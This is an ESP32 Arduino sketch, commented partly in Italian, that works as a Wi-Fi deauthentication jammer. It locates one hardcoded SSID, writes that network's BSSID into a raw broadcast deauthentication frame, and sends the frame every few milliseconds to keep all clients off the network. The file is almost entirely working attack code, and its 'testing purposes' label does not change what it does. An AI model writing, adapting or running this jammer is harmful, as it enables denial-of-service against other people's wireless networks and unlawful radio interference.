/*
================================================================================
ESP32 Wi-Fi Jammer
Targets a specific SSID and disrupts its connection.
Created by Jules for testing purposes.
================================================================================
*/

#include "WiFi.h"
#include "esp_wifi.h"

// ================================================================================
// CONFIGURAZIONE WIFI JAMMER
// ================================================================================
const char* WIFI_SSID = "SKYWIFI_JXEFE";

// ================================================================================
// VARIABILI GLOBALI
// ================================================================================
uint8_t bssid[6];
int channel;
bool target_locked = false;

// Struttura del pacchetto di deautenticazione
uint8_t deauth_frame[] = {
  0xC0, 0x00, 0x3A, 0x01,
  0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, // Destination MAC (Broadcast)
  0x00, 0x00, 0x00, 0x00, 0x00, 0x00, // Source MAC (BSSID of AP)
  0x00, 0x00, 0x00, 0x00, 0x00, 0x00, // BSSID of AP
  0xF0, 0xFF, 0x07, 0x00
};

// ================================================================================
// FUNZIONI PRINCIPALI
// ================================================================================
void scanAndFindTarget() {
  Serial.println("Scanning for Wi-Fi networks...");
  int n = WiFi.scanNetworks();
  Serial.println("Scan complete.");

  if (n == 0) {
    Serial.println("No networks found.");
  } else {
    Serial.print(n);
    Serial.println(" networks found.");
    for (int i = 0; i < n; ++i) {
      if (strcmp(WIFI_SSID, WiFi.SSID(i).c_str()) == 0) {
        Serial.print("Target network found: ");
        Serial.println(WiFi.SSID(i));
        Serial.print("BSSID: ");
        Serial.println(WiFi.BSSIDstr(i));
        Serial.print("Channel: ");
        Serial.println(WiFi.channel(i));

        memcpy(bssid, WiFi.BSSID(i), 6);
        channel = WiFi.channel(i);
        target_locked = true;

        // Imposta il BSSID nel pacchetto di deautenticazione
        memcpy(&deauth_frame[10], bssid, 6);
        memcpy(&deauth_frame[16], bssid, 6);

        return;
      }
    }
  }
  Serial.println("Target network not found.");
}

void setup() {
  Serial.begin(115200);

  // Imposta l'ESP32 in modalità station
  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  delay(100);

  scanAndFindTarget();

  if (target_locked) {
    // Imposta il canale Wi-Fi
    esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
    Serial.println("Wi-Fi channel set.");
  }
}

void loop() {
  if (target_locked) {
    Serial.println("Sending deauthentication frame...");
    esp_wifi_send_pkt_freedom(deauth_frame, sizeof(deauth_frame), 0);
    delay(5); // Invia pacchetti a intervalli regolari
  } else {
    Serial.println("No target. Rescanning...");
    scanAndFindTarget();
    delay(5000);
  }
}
